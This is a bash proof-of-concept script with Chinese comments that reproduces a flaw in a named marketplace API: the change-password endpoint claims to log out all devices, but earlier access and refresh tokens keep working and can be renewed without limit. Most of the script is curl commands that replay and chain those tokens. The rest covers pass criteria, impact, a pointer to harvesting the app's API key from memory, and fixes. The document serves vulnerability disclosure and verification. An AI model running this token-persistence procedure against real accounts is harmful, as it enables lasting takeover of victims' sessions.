#!/usr/bin/env bash
# ---------------------------------------------------------------------------
# OnePlace marketplace-api：change-password 谎报"已登出所有设备"，实际不吊销任何 token
# 复现手册 —— finding_id=1260 / task#182 / 2026-11-10 实测（已 verified）
#
# 漏洞一句话：改密成功（200 + "You have been logged out of all devices."）后
#   · 改密前签发的 access token 仍 200 读 /v1/profile
#   · 改密前签发的 refresh token 仍 200 换新（5s / 45s 均成立），且每次刷新返回新 RT、
#     tokenFamily 不变、exp-iat=604800 每次重新计时 7 天 → 轮换链可无限延续
#   · 同语义的 /auth/logout-all 打同一 RT → 400 INVALID_REFRESH_TOKEN（阳性对照，证明吊销机制存在）
#
# 凭据一律占位符：<API_KEY> / <EMAIL> / <OLDPWD> / <NEWPWD> / <ACCOUNT_ID>
# ---------------------------------------------------------------------------

T=https://marketplace-api.oneplace-platform.com
K='X-API-Key: <API_KEY>'      # App 内置常量；获取方式见 kb#1059（Flutter dart-heap 明文收割 + 三态 oracle）
J='Content-Type: application/json'
DEV='samsung SM-G991B Android 13'
APPV='1.0.9'

# 所有请求必须直连：本机 mitm/公司代理会把 200 改写成 403 或代理页（头号假阴性）
req() { curl -sS -m 20 --noproxy '*' "$@"; }

# 小工具：从 JSON 取字段
jget() { python3 -c 'import json,sys;print(json.load(open(sys.argv[1]))["data"][sys.argv[2]])' "$1" "$2"; }

# ---------------------------------------------------------------------------
# 0) 前置
#   - 一枚能过网关的 X-API-Key（App 内置常量）
#   - 一个自有已注册账号（口令已知，改密后要能改回）
#   - 全流程串行、请求间隔 ≥0.4s
# ---------------------------------------------------------------------------

# ---------------------------------------------------------------------------
# 1) 取两套"改密前"会话（同一账号登录两次，tokenFamily 不同）
#    判据：两次都 200 LOGIN_SUCCESS，data.accessToken / data.refreshToken 均不同
# ---------------------------------------------------------------------------
req -X POST "$T/app/api/v1/auth/login" -H "$K" -H "$J" \
  -d "{\"email\":\"<EMAIL>\",\"password\":\"<OLDPWD>\",\"deviceInfo\":\"$DEV\",\"appVersion\":\"$APPV\"}" \
  -o 401_A_login.json -w '[A login %{http_code} %{size_download}B]\n'
req -X POST "$T/app/api/v1/auth/login" -H "$K" -H "$J" \
  -d "{\"email\":\"<EMAIL>\",\"password\":\"<OLDPWD>\",\"deviceInfo\":\"$DEV\",\"appVersion\":\"$APPV\"}" \
  -o 402_B_login.json -w '[B login %{http_code} %{size_download}B]\n'

AT_A=$(jget 401_A_login.json accessToken); RT_A=$(jget 401_A_login.json refreshToken)
AT_B=$(jget 402_B_login.json accessToken); RT_B=$(jget 402_B_login.json refreshToken)

# ---------------------------------------------------------------------------
# 2) 用 A 的 access token 改密 —— 注意服务端的安全承诺文案
#    期望：200 / ~236B
#    {"code":"200","reason":"PASSWORD_RESET_SUCCESS","status":"Password Reset Successful",
#     "message":"Password reset completed successfully. You have been logged out of all devices.",
#     "success":true}
# ---------------------------------------------------------------------------
req -X PUT "$T/app/api/v1/profile/change-password" \
  -H "$K" -H "$J" -H "Authorization: Bearer $AT_A" \
  -d '{"currentPassword":"<OLDPWD>","newPassword":"<NEWPWD>","confirmNewPassword":"<NEWPWD>"}' \
  -o 403_cp.json -w '[change-password %{http_code} %{size_download}B]\n'
cat 403_cp.json

# ---------------------------------------------------------------------------
# 3) 漏洞本体 ①：改密前的 refresh token 仍然有效（等 5 秒即可，无需长等）
#    期望：200 / ~920B {"reason":"REFRESH_TOKEN_SUCCESS","data":{"accessToken":"eyJ...","refreshToken":"eyJ..."}}
#    关键细节判据：新 RT 的 tokenFamily 与改密前一致；exp-iat=604800（每次刷新重新计时 7 天）
# ---------------------------------------------------------------------------
sleep 5
req -X POST "$T/app/api/v1/auth/refresh-token" -H "$K" -H "$J" \
  -d "{\"refreshToken\":\"$RT_A\"}" -o 404_A_RT_after_cp.json -w '[A RT after cp %{http_code} %{size_download}B]\n'
req -X POST "$T/app/api/v1/auth/refresh-token" -H "$K" -H "$J" \
  -d "{\"refreshToken\":\"$RT_B\"}" -o 405_B_RT_after_cp.json -w '[B RT after cp %{http_code} %{size_download}B]\n'
cat 404_A_RT_after_cp.json

# 3b) 轮换链可无限延续：拿上一步返回的新 RT 再刷两次，均应 200 且每次返回更新的 RT
RT_A2=$(jget 404_A_RT_after_cp.json refreshToken)
req -X POST "$T/app/api/v1/auth/refresh-token" -H "$K" -H "$J" \
  -d "{\"refreshToken\":\"$RT_A2\"}" -o 503_RT_roll1.json -w '[roll1 %{http_code} %{size_download}B]\n'
RT_A3=$(jget 503_RT_roll1.json refreshToken)
req -X POST "$T/app/api/v1/auth/refresh-token" -H "$K" -H "$J" \
  -d "{\"refreshToken\":\"$RT_A3\"}" -o 504_RT_roll2.json -w '[roll2 %{http_code} %{size_download}B]\n'

# ---------------------------------------------------------------------------
# 4) 漏洞本体 ②：改密前的 access token 仍然可用
#    期望：200 / ~444B {"reason":"SUCCESS","data":{"accountId":<ACCOUNT_ID>,"email":"<EMAIL>",...}}
#    阴性对照（必做）：同一端点不带 Authorization → 401 / ~174B
#    {"error":"Unauthorized","message":"Access token is required. ..."}
# ---------------------------------------------------------------------------
req "$T/app/api/v1/profile" -H "$K" -H "Authorization: Bearer $AT_A" \
  -o 406_A_AT_after_cp.json -w '[A AT after cp %{http_code} %{size_download}B]\n'
req "$T/app/api/v1/profile" -H "$K" -H "Authorization: Bearer $AT_B" \
  -o 407_B_AT_after_cp.json -w '[B AT after cp %{http_code} %{size_download}B]\n'
req "$T/app/api/v1/profile" -H "$K" \
  -o 408_noauth.json -w '[no-auth control %{http_code} %{size_download}B]\n'
cat 406_A_AT_after_cp.json

# ---------------------------------------------------------------------------
# 5) 排除"异步延迟吊销"：另起一套改密前会话 D，改密后等 45 秒再刷新
#    （本步必须在改密之前先登录 D 并存下 RT_D / AT_D；实测 45s 后仍 200）
# ---------------------------------------------------------------------------
# 简化写法：先 login 取 RT_D，再重复步骤 2 改密，然后：
#   sleep 45
#   curl ... -d "{\"refreshToken\":\"$RT_D\"}"  → 期望仍 200 REFRESH_TOKEN_SUCCESS
#   curl ... GET /profile -H "Authorization: Bearer $AT_D" → 期望仍 200
# 实测结果：603_D_RT_after45s.body = 200/920B，604_D_AT_after45s.body = 200/444B

# ---------------------------------------------------------------------------
# 6) 阳性对照（本条的定案证据）：logout-all 能真正吊销同一 RT
#    期望：200 {"reason":"LOGOUT_ALL_SUCCESS","message":"Logged out from all devices successfully"}
#    随后同一 RT 刷新 → 400 / ~206B {"reason":"INVALID_REFRESH_TOKEN"}
# ---------------------------------------------------------------------------
req -X POST "$T/app/api/v1/auth/logout-all" -H "$K" -H "$J" \
  -H "Authorization: Bearer $AT_A" -d '{}' \
  -o 302_logout_all.json -w '[logout-all %{http_code} %{size_download}B]\n'
cat 302_logout_all.json
req -X POST "$T/app/api/v1/auth/refresh-token" -H "$K" -H "$J" \
  -d "{\"refreshToken\":\"$RT_A\"}" \
  -o 303_RT_after_logoutall.json -w '[RT after logout-all %{http_code} %{size_download}B]\n'
cat 303_RT_after_logoutall.json      # 必须 400 INVALID_REFRESH_TOKEN

# ---------------------------------------------------------------------------
# 7) 复位口令（必做，避免影响后续 worker）
# ---------------------------------------------------------------------------
req -X PUT "$T/app/api/v1/profile/change-password" \
  -H "$K" -H "$J" -H "Authorization: Bearer $AT_A" \
  -d '{"currentPassword":"<NEWPWD>","newPassword":"<OLDPWD>","confirmNewPassword":"<OLDPWD>"}' \
  -o 701_restore.json -w '[restore %{http_code} %{size_download}B]\n'

# ===========================================================================
# 判据汇总（四条同时成立才算成立）
# ===========================================================================
# ① 改密 200 且 message 明确含 "You have been logged out of all devices"
# ② 改密前 RT 改密后 refresh-token 仍 200 REFRESH_TOKEN_SUCCESS，且连续轮换始终 200
#    （tokenFamily 不变、exp-iat=604800 → 无界持久化，不是"只活一小会"）
# ③ 改密前 AT 改密后 GET /v1/profile 仍 200 且返回本人 accountId；无 Authorization 同端点 401
# ④ 阳性对照：/auth/logout-all 后同一 RT → 400 INVALID_REFRESH_TOKEN
#    （没有 ④ 就不能下结论——否则无法排除"该实现 RT 本来就永不失效"）
# 加强项：改密后等 45s 再刷仍 200，排除异步延迟吊销。
#
# 不成立 / 已修复的形态：
#   - ② 返回 400 INVALID_REFRESH_TOKEN  → 该版本已补 refresh 撤销，退回 kb#1090 的口径（仅 access 存活 5h，medium）
#   - ③ 返回 401                        → token 版本号/passwordChangedAt 校验已生效
#   - ④ 也返回 200                      → 不是"漏撤销"，而是整族 RT 无状态不可撤销，结论要改写
#
# ===========================================================================
# 常见失败原因（按踩坑频率排序）
# ===========================================================================
# 1) 没加 --noproxy '*'：走本机 mitm/公司代理，200 变 403 或代理拦截页 —— 头号误判
# 2) 用改密后重新登录的新 AT/RT 去测：必然 200，是假阳性。必须锁定"改密前"签发的那一套
# 3) 只测 access token 就收工：会得到"5h 有界"的偏轻结论，漏掉真正的无界问题（refresh 层）
# 4) 漏带 X-API-Key：网关层先挡，拿不到业务语义（401/403 与 token 无关）
# 5) 新口令不满足复杂度策略：change-password 回 400，误以为链路不通；先按目标策略造口令
# 6) refresh 是单次使用（一次性轮换）：连续刷新时必须用"上一步刚返回的新 RT"，否则会得到 400 假阴性
# 7) 请求过密触发限速：包间保持 ≥0.4s，串行执行
# 8) 忘了复位口令：后续 worker 用旧口令登录失败，误报"账号不可用"
#
# ===========================================================================
# 影响与定级
# ===========================================================================
# - 受害者发现账号被盗后主动改密，验证者会话完全不受影响；旧 refresh 每 7 天内用一次即可永久续期，
#   等价永久接管（无界）。响应文案还给用户"已登出所有设备"的错误安全感，会误导受害者放弃进一步处置。
# - 前置是验证者已持有该账号的 refresh token（需先有一次获取/接管），故不按"任意用户直接接管"定 critical，定 high。
# - 同根因第二入口（不重复定级）：/auth/logout-all 后旧 access token 仍 200 读 /profile（无状态 JWT 未撤）。
#
# ===========================================================================
# 与相邻结论的边界（重要，别混）
# ===========================================================================
# - kb#1090（finding 1165）：/auth/reset-password 路径确实吊销了 refresh（400 INVALID_REFRESH_TOKEN），
#   只有 access 存活 5h → medium。本条是"若 refresh 仍 200 则升级"的那一支，且是另一条 endpoint（change-password）。
# - 同一目标的 /auth/logout-all：能撤 refresh，但不撤 access（5h 窗口）。
#   三条路径合起来看：reset-password 撤 refresh、logout-all 撤 refresh、change-password 两个都不撤 —— 单点漏撤销。
#
# ===========================================================================
# 修复建议
# ===========================================================================
# 1) change-password 与 reset-password / logout-all 共用同一"全端下线"实现（用户级 tokenVersion++ 或
#    passwordChangedAt 校验 iat，refresh 表按 userId 全删）
# 2) refresh token 表增加 revoked_at，改密时按 accountId 批量置位
# 3) 只有撤销真正生效后才返回 "logged out of all devices" 文案，否则文案应如实描述